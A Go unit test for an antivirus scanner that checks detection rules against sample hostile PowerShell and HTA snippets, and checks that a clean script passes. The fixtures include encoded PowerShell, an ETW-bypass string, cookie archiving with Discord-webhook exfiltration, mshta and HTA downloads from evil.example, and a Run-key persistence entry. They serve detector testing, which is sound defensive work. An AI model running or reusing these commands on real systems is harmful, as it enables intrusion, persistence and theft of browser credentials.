package av

import "testing"

func TestV6ScriptDetectorsAndCleanFP(t *testing.T) {
	ps := []byte(`powershell -enc SQBFAFgA
etwEventWrite VirtualProtect ntdll.dll
iwr https://discord.com/api/webhooks/123/abc
Compress-Archive -Path cookies -DestinationPath c.zip
Start-Process mshta http://evil.example/p.hta
Set-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run -Value x -Data "powershell -enc AAAA"`)
	r := avScanBytes(t, "stage.ps1", ps, nil)
	for _, rule := range []string{"POWERSHELL_ETW_BYPASS", "STEALER_WEBHOOK_EXFIL", "SCRIPT_LOLBIN_CHAIN", "SCRIPT_PERSISTENCE_CHAIN"} {
		if !hasFinding(r, rule, "stage.ps1", "") {
			t.Fatalf("missing %s: %+v", rule, r.Findings)
		}
	}
	hta := []byte(`<script>CreateObject("WScript.Shell").Run "powershell -enc http://evil.example/x";</script>`)
	rh := avScanBytes(t, "stage.hta", hta, nil)
	if !hasFinding(rh, "SCRIPT_HTA_DOWNLOAD_EXEC", "stage.hta", "") {
		t.Fatalf("missing SCRIPT_HTA_DOWNLOAD_EXEC: %+v", rh.Findings)
	}
	clean := []byte("Write-Host 'hello world'\nGet-ChildItem .\n# amsi lsass note\n")
	rc := avScanBytes(t, "clean.ps1", clean, nil)
	if len(rc.Findings) != 0 || rc.State != "clear" {
		t.Fatalf("clean script flagged: state=%s findings=%+v", rc.State, rc.Findings)
	}
}
